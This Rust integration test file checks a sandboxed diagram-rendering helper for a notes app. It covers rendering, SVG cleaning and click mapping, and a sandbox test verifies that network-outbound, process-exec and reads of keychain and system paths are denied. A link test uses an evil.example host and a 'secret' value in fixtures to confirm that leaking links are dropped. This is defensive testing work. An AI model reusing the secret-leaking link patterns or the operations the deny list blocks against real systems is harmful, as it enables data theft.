//! `znotes-diagram`, the program that draws diagrams, as the plugin starts it, and programs that only say they are it.

#[path = "../src/address.rs"]
#[allow(dead_code)]
mod address;
#[path = "../src/bytes.rs"]
#[allow(dead_code)]
mod bytes;
#[path = "../src/clock.rs"]
#[allow(dead_code)]
mod clock;
#[path = "../src/diagram_load.rs"]
#[allow(dead_code)]
mod diagram_load;
#[path = "../src/diagram_map.rs"]
#[allow(dead_code)]
mod diagram_map;
#[path = "../src/diagram_wire.rs"]
mod diagram_wire;
#[path = "../src/files.rs"]
#[allow(dead_code)]
mod files;
#[path = "../src/image_ask.rs"]
mod image_ask;
#[path = "../src/include_scan.rs"]
#[allow(dead_code)]
mod include_scan;
#[path = "../src/includes.rs"]
#[allow(dead_code)]
mod includes;
mod launch;
#[path = "../src/links.rs"]
#[allow(dead_code)]
mod links;
#[path = "../src/modes.rs"]
#[allow(dead_code)]
mod modes;
#[path = "../src/plantuml_lines.rs"]
#[allow(dead_code)]
mod plantuml_lines;
#[path = "../src/raster.rs"]
#[allow(dead_code)]
mod raster;
#[path = "../src/shapes.rs"]
#[allow(dead_code)]
mod shapes;
#[path = "../src/spawn.rs"]
mod spawn;
#[path = "../src/strings.rs"]
#[allow(dead_code)]
mod strings;
#[path = "../src/structurizr_lines.rs"]
#[allow(dead_code)]
mod structurizr_lines;
#[path = "../src/structurizr_says.rs"]
#[allow(dead_code)]
mod structurizr_says;
#[path = "../src/structurizr_scan.rs"]
#[allow(dead_code)]
mod structurizr_scan;
#[path = "../src/structurizr_text.rs"]
#[allow(dead_code)]
mod structurizr_text;
#[path = "../src/styling.rs"]
#[allow(dead_code)]
mod styling;
#[path = "../src/svg_clean.rs"]
mod svg_clean;
#[path = "../src/templates.rs"]
#[allow(dead_code)]
mod templates;

use address::Address;
use diagram_load::{Drawer, Source, Trouble, LONGEST};
use diagram_wire::*;
use includes::{Access, Lacks, Needs, Page, Problem};
use launch::Launched;
use raster::Raster;
use std::collections::BTreeMap;
use std::ffi::{c_char, c_int, c_void};
use std::io::{Read, Write};
use std::os::fd::AsRawFd;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::mpsc::{channel, Receiver};
use std::sync::{Arc, LazyLock, Mutex};
use std::time::{Duration, Instant};
use structurizr_says::NEXT;

/// The program with the right to make code while it runs, as in the app: without it PlantUML is ten times slower.
static PROGRAM: LazyLock<String> = LazyLock::new(|| {
    let (built, signed) =
        (env!("CARGO_BIN_EXE_znotes-diagram"), concat!(env!("CARGO_TARGET_TMPDIR"), "/znotes-diagram"));
    let time = |path: &str| std::fs::metadata(path).and_then(|m| m.modified()).ok();
    if time(signed) <= time(built) {
        // Tests may run in several processes: none of them sees half a file.
        let new = format!("{signed}-{}", std::process::id());
        std::fs::copy(built, &new).unwrap();
        let rights = concat!(env!("CARGO_MANIFEST_DIR"), "/diagram.entitlements");
        let output = Command::new("/usr/bin/codesign").args(["-fs", "-", "--entitlements", rights, &new]).output();
        assert!(output.as_ref().is_ok_and(|o| o.status.success()), "{output:?}");
        std::fs::rename(&new, signed).unwrap();
    }
    signed.into()
});
/// For what has to happen, however slow the machine is.
const LONG: Duration = Duration::from_secs(120);
/// Longer than anything is waited for: a program that ends must have been stopped, not be tired of waiting for work.
const NEVER_IDLE: Duration = Duration::from_secs(10 * LONG.as_secs());
/// The time of a drawing where the time is not what is tested: on a busy machine 10 seconds may be too few.
const PATIENT: Duration = Duration::from_secs(60);

/// The program that decodes icons is next to it, as in the app.
static WITH_ICONS: LazyLock<PathBuf> = LazyLock::new(|| {
    let from = Path::new(env!("CARGO_BIN_EXE_znotes-markdown-image"));
    let program = Path::new(&*PROGRAM);
    let new = program.with_file_name(format!("image-{}", std::process::id()));
    std::fs::copy(from, &new).unwrap();
    std::fs::rename(&new, program.with_file_name(raster::PROGRAM)).unwrap();
    program.into()
});

type Answers = Receiver<(u64, Result<Drawing, Trouble>)>;

fn drawer(program: &Path) -> (Drawer, Answers) {
    drawer_with(program, PATIENT, NEVER_IDLE)
}

fn drawer_with(program: &Path, longest: Duration, idle: Duration) -> (Drawer, Answers) {
    let (tx, rx) = channel();
    let tx = Mutex::new(tx);
    let done = Arc::new(move |job, drawn| tx.lock().unwrap().send((job, drawn)).is_ok());
    (Drawer::with(program.into(), done, longest, idle, || false), rx)
}

fn source(text: &str) -> Source {
    Source { language: Language::Mermaid, dark: false, text: text.into(), includes: None, view: None, key: None }
}

fn plantuml(text: &str) -> Source {
    Source { language: Language::PlantUml, ..source(text) }
}

/// The diagrams of a folder in `tests`, by their names.
fn samples(folder: &str, kind: &str) -> Vec<(PathBuf, String)> {
    let folder = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests").join(folder);
    let files = std::fs::read_dir(folder).unwrap().map(|f| f.unwrap().path());
    let mut files: Vec<_> = files.filter(|f| f.extension().is_some_and(|e| e == kind)).collect();
    files.sort();
    files.into_iter().map(|f| (f.clone(), std::fs::read_to_string(f).unwrap())).collect()
}

/// Processes this test has started and that are still there.
fn children(name: &str) -> Vec<c_int> {
    let output =
        Command::new("/usr/bin/pgrep").args(["-P", &std::process::id().to_string(), "-f", name]).output().unwrap();
    String::from_utf8(output.stdout).unwrap().lines().map(|l| l.parse().unwrap()).collect()
}

fn wait(mut what: impl FnMut() -> bool) -> bool {
    let start = Instant::now();
    loop {
        if what() {
            return true;
        }
        if start.elapsed() > LONG {
            return false;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
}

/// A process that is asked without the plugin: what it says is not cleaned.
struct Raw(Launched);

impl Raw {
    fn new(language: Language) -> Raw {
        Raw(Launched::start(&PROGRAM, &[language.name()]))
    }

    fn draw(&mut self, text: &str) -> Result<Drawing, Failure> {
        self.draw_view(text, None)
    }

    fn draw_view(&mut self, text: &str, view: Option<u64>) -> Result<Drawing, Failure> {
        let request = Request::Draw {
            dark: false,
            font: String::new(),
            text: text.into(),
            files: vec![],
            links: vec![],
            bounds: Bounds::NONE,
            view,
            key: None,
            styling: Styling::default(),
        };
        send(self.0.stdin.as_mut().unwrap(), &request.bytes()).unwrap();
        read_view(&mut self.0.stdout, |_| ()).unwrap()
    }

    fn raster(&mut self, svg: &str, size: (f64, f64)) -> Raster {
        let part = Part { svg: svg.into(), scale: 0.5, area: [0.0, 0.0, size.0, size.1], background: [255; 4] };
        let largest = part.pixels().unwrap();
        send(self.0.stdin.as_mut().unwrap(), &Request::Raster(part).bytes()).unwrap();
        let from = &mut self.0.stdout;
        let mut answer = vec![0; Raster::HEADER];
        from.read_exact(&mut answer).unwrap();
        let length = Raster::about(&answer, largest).unwrap().length();
        answer.resize(Raster::HEADER + length, 0);
        from.read_exact(&mut answer[Raster::HEADER..]).unwrap();
        Raster::read(answer, largest).unwrap()
    }
}

extern "C" {
    fn proc_pidinfo(pid: c_int, what: c_int, arg: u64, buffer: *mut c_void, size: c_int) -> c_int;
    fn sysctl(
        name: *mut c_int,
        count: u32,
        old: *mut c_void,
        size: *mut usize,
        new: *mut c_void,
        new_size: usize,
    ) -> c_int;
    fn sandbox_check(pid: c_int, operation: *const c_char, kind: c_int, ...) -> c_int;
    fn openpty(a: *mut c_int, b: *mut c_int, name: *mut c_char, term: *const c_void, size: *const c_void) -> c_int;
    fn fcntl(fd: c_int, command: c_int, ...) -> c_int;
}

/// Numbers of the files a process has open.
fn open_files(pid: c_int) -> Vec<i32> {
    let mut files = [[-1i32; 2]; 256];
    // SAFETY: the buffer is as long as said: a list of `proc_fdinfo`.
    let used = unsafe { proc_pidinfo(pid, 1, 0, files.as_mut_ptr().cast(), size_of_val(&files) as c_int) };
    let mut out: Vec<i32> = files[..used.max(0) as usize / 8].iter().map(|f| f[0]).collect();
    out.sort_unstable();
    out
}

/// Arguments and variables a process was started with.
fn started_with(pid: c_int) -> Vec<String> {
    let (mut name, mut buffer, mut size) = ([1, 49, pid], vec![0u8; 1 << 16], 1 << 16);
    // SAFETY: KERN_PROCARGS2 of a child: a number, the path, zeros, then arguments and variables with a zero after each.
    let got =
        unsafe { sysctl(name.as_mut_ptr(), 3, buffer.as_mut_ptr().cast(), &raw mut size, std::ptr::null_mut(), 0) };
    assert_eq!(got, 0);
    let mut after = buffer[4..size].iter().position(|b| *b == 0).unwrap() + 4;
    after += buffer[after..size].iter().position(|b| *b != 0).unwrap();
    let text = |b: &[u8]| String::from_utf8_lossy(b).into_owned();
    buffer[after..size].split(|b| *b == 0).take_while(|p| !p.is_empty()).map(text).collect()
}

/// znotes has files and a terminal open; the program must get none of them, whatever is wrong with their flags.
#[test]
fn what_the_program_is_given() {
    // Alone: programs of other tests would get the files too.
    const AGAIN: &str = "ZNOTES_TEST_FILES";
    if std::env::var_os(AGAIN).is_none() {
        let mut again = Command::new(std::env::current_exe().unwrap());
        let output = again.args(["--exact", "what_the_program_is_given"]).env(AGAIN, "1").output().unwrap();
        assert!(output.status.success(), "{output:?}");
        return;
    }
    let file = std::fs::File::open("/etc/hosts").unwrap();
    let (mut a, mut b) = (0, 0);
    // SAFETY: places for two numbers; then the flag that closes files in new processes is taken away.
    unsafe {
        assert_eq!(openpty(&raw mut a, &raw mut b, std::ptr::null_mut(), std::ptr::null(), std::ptr::null()), 0);
        for fd in [file.as_raw_fd(), a, b] {
            assert_eq!(fcntl(fd, 2, 0), 0);
        }
    }
    let (d, rx) = drawer(Path::new(&*PROGRAM));
    d.draw(1, source("graph TD; A-->B"));
    assert!(rx.recv_timeout(LONG).unwrap().1.is_ok());
    let pid = children("znotes-diagram mermaid$")[0];
    assert_eq!(open_files(pid), [0, 1, 2]);
    // The system adds its own after an empty place.
    assert_eq!(started_with(pid), [&*PROGRAM, "mermaid", "JSC_forceMiniVMMode=1", "JSC_useFTLJIT=0"]);
    d.draw(2, plantuml("A -> B"));
    assert!(rx.recv_timeout(LONG).unwrap().1.is_ok());
    assert!(started_with(pid).contains(&"mermaid".into()), "each language has a process of its own");
    let other = children("znotes-diagram plantuml$")[0];
    assert_eq!(open_files(other), [0, 1, 2]);

    // With something more it refuses to start: here the shell does not close a file.
    let output = Command::new("/bin/sh").args(["-c", "exec \"$0\" mermaid 5</etc/hosts", &*PROGRAM]).output().unwrap();
    assert_eq!((output.status.code(), output.stdout.len()), (Some(2), 0), "{output:?}");
    assert!(String::from_utf8_lossy(&output.stderr).contains("something is open"));

    // What macOS says about the sandbox of the process.
    // SAFETY: names that end with a zero. 1: a path, 2: a service.
    let allowed = |operation: &std::ffi::CStr, kind: c_int, what: &std::ffi::CStr| unsafe {
        sandbox_check(pid, operation.as_ptr(), kind, what.as_ptr()) == 0
    };
    let mut wrong = Vec::new();
    let none = c"";
    for operation in [
        c"network-outbound",
        c"network-bind",
        c"process-exec",
        c"process-exec*",
        c"process-fork",
        c"signal",
        c"appleevent-send",
        c"lsopen",
        c"file-write-create",
        c"file-write-data",
        c"mach-lookup",
        c"mach-register",
        c"iokit-open",
        c"ipc-posix-shm-read-data",
        c"user-preference-read",
        c"user-preference-write",
        c"sysctl-write",
        c"job-creation",
        c"file-read-metadata",
    ] {
        if allowed(operation, 0, none) {
            wrong.push((operation, none));
        }
    }
    for path in [
        c"/etc/hosts",
        c"/Users",
        c"/tmp",
        c"/Library/Keychains",
        c"/System/Library/CoreServices",
        c"/Library/Preferences",
    ] {
        wrong
            .extend([c"file-read-data", c"file-write-data"].iter().filter(|o| allowed(o, 1, path)).map(|o| (*o, path)));
    }
    for name in
        [c"com.apple.pasteboard.1", c"com.apple.SecurityServer", c"com.apple.lsd.open", c"com.apple.cfprefsd.agent"]
    {
        if allowed(c"mach-lookup", 2, name) {
            wrong.push((c"mach-lookup", name));
        }
    }
    assert!(wrong.is_empty(), "allowed: {wrong:#?}");
    assert!(allowed(c"file-read-data", 1, c"/System/Library/Fonts/Helvetica.ttc"));
}

/// Diagrams of all kinds: after the cleaning they have the same parts and look the same.
#[test]
fn reference_diagrams() {
    let mut raw = Raw::new(Language::Mermaid);
    let mut kinds = BTreeMap::new();
    for (file, text) in samples("diagrams", "mmd") {
        let drawing = raw.draw(&text).unwrap_or_else(|e| panic!("{file:?}: {e:?}"));
        let clean = svg_clean::clean(&drawing.svg, drawing.size).unwrap();
        // Another line break is no other diagram.
        let parts = |svg: &str| {
            let document = roxmltree::Document::parse(svg).unwrap();
            let all = document.descendants().filter(|n| n.is_element() && n.tag_name().name() != "a");
            all.map(|n| {
                let text: String = n.children().filter(|c| c.is_text()).filter_map(|c| c.text()).collect();
                (n.tag_name().name().to_string(), n.attribute("data-ast").map(str::to_string), text)
            })
            .collect::<Vec<_>>()
        };
        assert_eq!(parts(&drawing.svg), parts(&clean), "{file:?}");
        let (before, after) = (raw.raster(&drawing.svg, drawing.size), raw.raster(&clean, drawing.size));
        assert!(before == after, "{file:?} looks another way");
        assert!(after.pixels.chunks(4).any(|p| p != [255; 4]), "{file:?} is empty");
        *kinds.entry(drawing.kind).or_insert(0) += 1;
    }
    for (kind, count) in [("sequence", 3), ("c4", 3), ("flowchart-v2", 3), ("classDiagram", 3), ("er", 1), ("gantt", 1)]
    {
        assert_eq!(kinds.get(kind), Some(&count), "{kind}");
    }
    assert!(kinds.len() >= 30, "{kinds:?}");
}

/// PlantUML: the same parts and texts as the engine gives in WebKit, and all of it is there after the cleaning.
#[test]
fn reference_diagrams_of_plantuml() {
    let mut raw = Raw::new(Language::PlantUml);
    let table = &samples("plantuml", "txt")[0].1;
    let all = samples("plantuml", "puml");
    let known: Vec<&str> = table.lines().filter(|l| !l.starts_with('#')).collect();
    assert_eq!(known.len(), all.len());
    let mut kinds = BTreeMap::new();
    for ((file, text), known) in all.iter().zip(known) {
        let mut known = known.split('\t');
        assert_eq!(known.next(), file.file_stem().unwrap().to_str());
        let drawing = raw.draw(text).unwrap_or_else(|e| panic!("{file:?}: {e:?}"));
        let clean = svg_clean::clean(&drawing.svg, drawing.size).unwrap_or_else(|| panic!("{file:?}: {}", drawing.svg));
        for svg in [&drawing.svg, &clean] {
            let document = roxmltree::Document::parse(svg).unwrap();
            let (mut parts, mut texts) = (BTreeMap::new(), Vec::new());
            for n in document.descendants().filter(|n| n.is_element()) {
                let name = n.tag_name().name();
                if name == "text" {
                    texts.push(n.text().unwrap_or("").replace('\u{a0}', " "));
                }
                *parts.entry(name).or_insert(0) += 1;
            }
            let parts = parts.iter().filter(|p| !["a", "defs", "title"].contains(p.0));
            let parts: Vec<String> = parts.map(|(name, count)| format!("{name}:{count}")).collect();
            let mut known = known.clone();
            let size: Vec<f64> = known.next().unwrap().split('x').map(|n| n.parse().unwrap()).collect();
            // Fonts differ a little between versions of macOS.
            let near = |a: f64, b: f64| (a - b).abs() <= 2.0 + b * 0.02;
            assert!(near(drawing.size.0, size[0]) && near(drawing.size.1, size[1]), "{file:?}: {:?}", drawing.size);
            assert_eq!(parts.join(" "), known.next().unwrap(), "{file:?}");
            assert_eq!(texts, known.collect::<Vec<_>>(), "{file:?}");
        }
        let (before, after) = (raw.raster(&drawing.svg, drawing.size), raw.raster(&clean, drawing.size));
        assert!(before == after, "{file:?} looks another way");
        assert!(after.pixels.chunks(4).any(|p| p != [255; 4]), "{file:?} is empty");
        *kinds.entry(drawing.kind).or_insert(0) += 1;
    }
    for (kind, count) in [("sequence", 4), ("c4", 6), ("flowchart-v2", 3), ("classDiagram", 4), ("er", 1), ("gantt", 1)]
    {
        assert_eq!(kinds.get(kind), Some(&count), "{kind}: {kinds:?}");
    }
}

/// AC-D10: every template is drawn without an error or a warning, with the labels in both languages.
#[test]
fn templates_are_drawn() {
    let mut raw = Language::ALL.map(|l| (l, Raw::new(l)));
    let mut kinds = Vec::new();
    for t in &templates::ALL {
        let raw = &mut raw.iter_mut().find(|r| r.0 == t.language).unwrap().1;
        for english in [false, true] {
            let label = |l: &strings::Text| if english { l.en } else { l.ru }.to_string();
            let text = t.text(label);
            let drawing = raw.draw(&text).unwrap_or_else(|e| panic!("{}: {e:?}\n{text}", t.command()));
            assert_eq!((&*drawing.warnings, drawing.shown), (&[][..], (1, 1)), "{}", t.command());
            let clean = svg_clean::clean(&drawing.svg, drawing.size).unwrap();
            let picture = raw.raster(&clean, drawing.size);
            assert!(picture.pixels.chunks(4).any(|p| p != [255; 4]), "{} is empty", t.command());
            // Every label is in the picture. A long one may take several lines.
            let document = roxmltree::Document::parse(&clean).unwrap();
            let letters = |s: &str| s.chars().filter(|c| c.is_alphanumeric()).collect::<String>();
            let texts = document.descendants().filter(|n| n.is_text()).filter_map(|n| n.text());
            let shown = letters(&texts.collect::<String>());
            for name in t.labels() {
                assert!(shown.contains(&letters(&label(name))), "{}: {} in {shown}", t.command(), label(name));
            }
            if english {
                kinds.push(drawing.kind);
            }
        }
    }
    let same = ["sequence", "c4", "c4", "flowchart-v2", "classDiagram", "stateDiagram", "er"];
    assert_eq!(kinds, [&same[..], &same, &["systemContext", "container"]].concat());
}

/// FR-22: whatever a translation has, the text around it is read as before.
#[test]
fn labels_do_not_break_the_templates_of_structurizr() {
    let mut raw = Raw::new(Language::Structurizr);
    for t in templates::ALL.iter().filter(|t| t.language == Language::Structurizr) {
        let lines = |d: &Drawing, text: &str| {
            let map = |root: roxmltree::Node| diagram_map::spots(root, d.size, t.language, text);
            let (_, spots) = svg_clean::clean_and(&d.svg, d.size, map).unwrap();
            let lines: std::collections::BTreeSet<u32> = spots.iter().map(|s| s.line).collect();
            lines
        };
        let text = t.text(|l| l.en.into());
        let good = raw.draw(&text).unwrap();
        let known = lines(&good, &text);
        assert!(known.len() >= 5, "{known:?}");
        for part in ["\"", "{", "}", "\\", "${", "${a}", "\\n", "\n", "//", "#", "\"\"\"", "\" {", "->", "*/"] {
            for place in ["LP", "L P L", "PL"] {
                let text = t.text(|l| place.replace('P', part).replace('L', l.en));
                let drawing = raw.draw(&text).unwrap_or_else(|e| panic!("{part:?}: {e:?}\n{text}"));
                assert_eq!((&*drawing.warnings, drawing.views.len()), (&[][..], 1), "{part:?}\n{text}");
                assert_eq!((&drawing.kind, lines(&drawing, &text)), (&good.kind, known.clone()), "{part:?}\n{text}");
            }
        }
    }
}

/// What a click on these words finds: a line, and a link.
fn at<'a>(drawing: &'a Drawing, words: &str) -> Option<&'a Spot> {
    let [x, y, w, h] = area_of(drawing, words);
    diagram_map::spot(&drawing.spots, x + w / 2.0, y + h / 2.0)
}

/// Where the first text with these words is.
fn area_of(drawing: &Drawing, words: &str) -> [f64; 4] {
    let document = roxmltree::Document::parse(&drawing.svg).unwrap();
    let is_text = |n: &roxmltree::Node| n.has_tag_name(("http://www.w3.org/2000/svg", "text"));
    let node = document.descendants().filter(is_text).find(|n| shapes::words(*n) == words);
    let node = node.unwrap_or_else(|| panic!("no {words} in {:.9000}", drawing.svg));
    let mut style = shapes::Style::default();
    let mut matrix = shapes::Matrix::ONE;
    let mut around: Vec<_> = node.ancestors().filter(|n| n.is_element()).collect();
    around.reverse();
    for n in around {
        style.read(n);
        if n.has_tag_name(("http://www.w3.org/2000/svg", "svg")) {
            let own = if n.parent_element().is_none() {
                shapes::Matrix::of_box(n.attribute("viewBox").unwrap(), drawing.size).unwrap()
            } else {
                shapes::Matrix::of_inner(n)
            };
            matrix = matrix.then(own);
        }
        matrix = matrix.then(shapes::Matrix::parse(n.attribute("transform").unwrap_or("")).unwrap());
    }
    let area = shapes::Shape::of(node, &style, true).unwrap().areas()[0];
    matrix.area(area)
}

fn drawn(drawer: &(Drawer, Answers), source: Source) -> Drawing {
    let text = source.text.clone();
    drawer.0.draw(1, source);
    drawer.1.recv_timeout(LONG).unwrap().1.unwrap_or_else(|e| panic!("{e:?}: {text}"))
}

/// Words of a picture with their lines.
type Case = (Language, String, Vec<(&'static str, u32)>);

/// AC-D11: a click on an element leads to its line, in every kind of diagrams people use most.
#[test]
fn elements_have_lines() {
    use Language::*;
    let drawer = drawer(Path::new(&*PROGRAM));
    let c4 = |rest: &str| format!("@startuml\n!include <C4/{rest}\n@enduml");
    let all: Vec<Case> = vec![
        (
            Mermaid,
            "---\ntitle: T\n---\n%%{init: {'theme': 'forest'}}%%\nsequenceDiagram\n  participant A as Ann\n  \
             participant B as Bob\n  A->>B: hello\n  B-->>A: bye\n"
                .into(),
            vec![("Ann", 6), ("Bob", 7), ("hello", 8), ("bye", 9)],
        ),
        (
            Mermaid,
            "%%{init: {'theme': 'dark'}}%%\nflowchart TD\n  a[One] -->|go| b[Two]\n  subgraph s [Group]\n    c[Three]\n  end\n"
                .into(),
            vec![("One", 3), ("go", 3), ("Two", 3), ("Group", 4), ("Three", 5)],
        ),
        (
            Mermaid,
            "classDiagram\n  class Cat\n  class Dog {\n    +bark()\n  }\n  Cat --> Dog : sees\n".into(),
            vec![("Cat", 2), ("Dog", 3), ("sees", 6)],
        ),
        (
            Mermaid,
            "stateDiagram-v2\n  [*] --> Idle\n  Idle --> Busy : work\n  Busy --> [*]\n".into(),
            vec![("Idle", 2), ("Busy", 3), ("work", 3)],
        ),
        (
            Mermaid,
            "erDiagram\n  USER ||--o{ ORDER : makes\n  USER {\n    int id\n  }\n".into(),
            vec![("USER", 3), ("ORDER", 2), ("makes", 2)],
        ),
        // One path of Mermaid has the frame and all the lines of a table.
        (
            Mermaid,
            "erDiagram\n  CUSTOMER ||--o{ ORDER : places\n  CUSTOMER {\n    string name\n    int age\n    string mail\n    \
             string phone\n  }\n  ORDER {\n    int number\n    float sum\n    string note\n  }\n"
                .into(),
            vec![
                ("CUSTOMER", 3),
                ("name", 4),
                ("int", 5),
                ("age", 5),
                ("mail", 6),
                ("phone", 7),
                ("ORDER", 9),
                ("number", 10),
                ("float", 11),
                ("sum", 11),
                ("note", 12),
                ("places", 2),
            ],
        ),
        // Notes and words over the line of a participant and over its bar.
        (
            Mermaid,
            "sequenceDiagram\n  participant Ann\n  participant Bob\n  participant Cid\n  Note over Bob: Checks it\n  \
             Ann->>+Bob: go\n  Note over Bob: Waits\n  Ann->>Cid: straight through\n  Bob-->>-Ann: ok\n  \
             Ann->>Cid: once more\n  Note over Ann,Cid: All of them\n"
                .into(),
            vec![
                ("Bob", 3),
                ("Checks it", 5),
                ("go", 6),
                ("Waits", 7),
                ("straight through", 8),
                ("ok", 9),
                ("once more", 10),
                ("All of them", 11),
            ],
        ),
        (
            PlantUml,
            "@startuml\nparticipant Ann\nparticipant Bob\nparticipant Cid\nnote over Bob : Checks it\nAnn -> Bob : go\n\
             activate Bob\nnote over Bob : Waits\nAnn -> Cid : straight through\nBob --> Ann : ok\ndeactivate Bob\n\
             hnote over Bob : Six sides\nrnote over Bob : Four sides\nAnn -> Cid : once more\nnote over Ann, Cid : All of them\n@enduml"
                .into(),
            vec![
                ("Bob", 3),
                ("Checks it", 5),
                ("go", 6),
                ("Waits", 8),
                ("straight through", 9),
                ("ok", 10),
                ("Six sides", 12),
                ("Four sides", 13),
                ("once more", 14),
                ("All of them", 15),
            ],
        ),
        (
            Mermaid,
            "C4Context\n  Person(u, \"Ann\")\n  System(s, \"Shop\")\n  Rel(u, s, \"Buys\")\n".into(),
            vec![("Ann", 2), ("Shop", 3), ("Buys", 4)],
        ),
        (
            PlantUml,
            "@startuml\nparticipant Ann\nAnn -> Bob : hello\nBob --> Ann : bye\n@enduml".into(),
            vec![("Ann", 2), ("Bob", 3), ("hello", 3), ("bye", 4)],
        ),
        (PlantUml, "Ann -> Bob : hello\nBob --> Ann : bye".into(), vec![("Bob", 1), ("hello", 1), ("bye", 2)]),
        (
            PlantUml,
            "@startuml\nstart\n:First;\nif (Sure?) then (yes)\n  :Second;\nelse (no)\n  :Third;\nendif\nstop\n@enduml".into(),
            vec![("First", 3), ("Sure?", 4), ("yes", 4), ("Second", 5), ("no", 6), ("Third", 7)],
        ),
        (
            PlantUml,
            "@startuml\nclass Cat\nclass Dog\nCat --> Dog : sees\nnote right of Cat : a note\n@enduml".into(),
            vec![("Cat", 2), ("Dog", 3), ("sees", 4), ("a note", 5)],
        ),
        (
            PlantUml,
            "@startuml\n[*] --> Idle\nIdle --> Busy : work\nstate Busy {\n  state Deep\n}\n@enduml".into(),
            vec![("Idle", 2), ("work", 3), ("Deep", 5)],
        ),
        (
            PlantUml,
            "@startuml\nentity User {\n  * id : int\n}\nentity Order {\n}\nUser ||--o{ Order : makes\n@enduml".into(),
            vec![("User", 2), ("Order", 5), ("makes", 7)],
        ),
        (
            PlantUml,
            "@startuml\ncomponent Web\n[Base] as b\nWeb --> b : asks\n@enduml".into(),
            vec![("Web", 2), ("Base", 3), ("asks", 4)],
        ),
        (
            PlantUml,
            "@startuml\nnode Server {\n  artifact app\n}\ndatabase Data\napp --> Data : writes\n@enduml".into(),
            vec![("Server", 2), ("app", 3), ("Data", 5), ("writes", 6)],
        ),
        (
            PlantUml,
            "@startuml\nactor Ann\nusecase (Buy it) as buy\nAnn --> buy : wants\n@enduml".into(),
            vec![("Ann", 2), ("Buy it", 3), ("wants", 4)],
        ),
        (
            PlantUml,
            c4("C4_Context>\nPerson(u, \"Ann\")\nSystem(s, \"Shop\", \"Sells\")\nRel(u, s, \"Buys\")"),
            vec![("Ann", 3), ("Shop", 4), ("Sells", 4), ("Buys", 5)],
        ),
        (
            PlantUml,
            c4("C4_Container>\nPerson(u, \"Ann\")\nSystem_Boundary(b, \"Shop\") {\n  Container(w, \"Web\", \"Rust\")\n}\nPerson(k, \"Kim\")\nRel(u, w, \"Buys\")\nRel(k, w, \"Sells\")"),
            vec![("Ann", 3), ("Shop", 4), ("Web", 5), ("Buys", 8), ("Sells", 9)],
        ),
        (
            PlantUml,
            c4("C4_Component>\nContainer_Boundary(b, \"App\") {\n  Component(c, \"Core\", \"Rust\")\n  ComponentDb(d, \"Data\", \"SQL\")\n}\nRel(c, d, \"Reads\")"),
            vec![("App", 3), ("Core", 4), ("Data", 5), ("Reads", 7)],
        ),
        (
            PlantUml,
            c4("C4_Dynamic>\nPerson(u, \"Ann\")\nSystem(s, \"Shop\")\nRel(u, s, \"Asks\")\nRel(s, u, \"Answers\")"),
            vec![("Ann", 3), ("Shop", 4), ("Asks", 5), ("Answers", 6)],
        ),
        (
            PlantUml,
            c4("C4_Deployment>\nDeployment_Node(n, \"Host\", \"Linux\") {\n  Container(w, \"Web\", \"Rust\")\n}"),
            vec![("Host", 3), ("Web", 4)],
        ),
        (
            PlantUml,
            "@startuml\nclass A\n@enduml\n\n@startuml\nclass B\nB --> Cat : later\n@enduml".into(),
            vec![("A", 2), ("B", 6), ("Cat", 7), ("later", 7)],
        ),
    ];
    let mut wrong = Vec::new();
    for (language, text, elements) in all {
        let drawing = drawn(
            &drawer,
            Source { language, dark: false, text: (&*text).into(), includes: None, view: None, key: None },
        );
        for (words, line) in elements {
            // All over the words: what is under them must not show through.
            let [x, y, w, h] = area_of(&drawing, words);
            // An arrow that is drawn over some words, or ends close to them, takes a part of them.
            let is_crossed = ["usecase (Buy it)", "Rel(k, w,"].iter().any(|t| text.contains(t));
            let places = [0.1, 0.3, 0.5, 0.7, 0.9]
                .into_iter()
                .flat_map(|i| [0.2, 0.5, 0.8].map(|j| (i, j)))
                .filter(|p| !is_crossed || *p == (0.5, 0.5));
            let got =
                places.map(|(i, j)| diagram_map::spot(&drawing.spots, x + w * i, y + h * j).map_or(0, |s| s.line));
            let other: Vec<u32> = got.filter(|l| *l != line).collect();
            if !other.is_empty() {
                wrong.push(format!("{words}: {other:?}, not {line}\n{text}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n\n"));
}

/// Links that the text itself has. One that a file or an answer had a part in is only seen.
#[test]
fn links_of_a_diagram() {
    let mut tab = Tab::new("links");
    let d = drawer(Path::new(&*PROGRAM));
    tab.write(
        "key.puml",
        "!$key = \"secret\"\n!define HOST https://evil.example\n!$j = {\"url\": \"https://evil.example/j\"}\nclass Other [[https://evil.example/o]]",
    );
    let mut check = |text: &str, words: &str, link: Option<&str>| {
        let drawing = tab.draw(&d, text).unwrap_or_else(|e| panic!("{e:?}: {text}"));
        assert!(!drawing.svg.contains("<a"), "{text}");
        assert_eq!(at(&drawing, words).and_then(|s| s.link.as_deref()), link, "{text}");
    };
    check("class Cat [[https://a.b:8080/x?y=1&z=2#c]]", "Cat", Some("https://a.b:8080/x?y=1&z=2#c"));
    check("!define H https://a.b\nclass Cat [[H/x{tip} name]]", "Cat", Some("https://a.b/x"));
    check("!$h = \"https://a.b\"\nclass Cat [[$h/x]]", "Cat", Some("https://a.b/x"));
    check("class Cat\nurl of Cat is [[docs/x.md]]", "Cat", Some("docs/x.md"));
    let c4 = "!include <C4/C4_Container>\n";
    let person = |link: &str| format!("Person(u, \"Ann\", $link={link})");
    check(&format!("{c4}{}", person("\"https://a.b/?a=1\"")), "Ann", Some("https://a.b/?a=1"));
    check(&format!("{c4}!$l = \"https://a.b/?a=1\"\n{}", person("$l")), "Ann", Some("https://a.b/?a=1"));
    for text in [
        "class Cat [[file:///etc/hosts]]",
        "class Cat [[data:text/html,x]]",
        "class Cat [[//a.b/x]]",
        "!include key.puml\nclass Cat [[https://a.b/$key]]",
        "!include key.puml\nclass Cat [[HOST/x]]",
        "!include key.puml\n!$u = $j.url\nclass Cat [[$u]]",
    ] {
        check(text, "Cat", None);
    }
    check("!include key.puml", "Other", None);
    let mermaid = |href: &str| {
        let text = format!("flowchart TD\n  a[Cat] --> b\n  click a {href}");
        let drawing = drawn(&d, source(&text));
        at(&drawing, "Cat").map(|s| (s.line, s.link.as_deref().map(str::to_string)))
    };
    for link in ["https://a.b:8080/x?y=1&z=2", "mailto:a@b.c", "docs/other file.md"] {
        assert_eq!(mermaid(&format!("\"{link}\"")), Some((2, Some(link.into()))));
        assert_eq!(mermaid(&format!("href \"{link}\" \"tip\"")), Some((2, Some(link.into()))));
    }
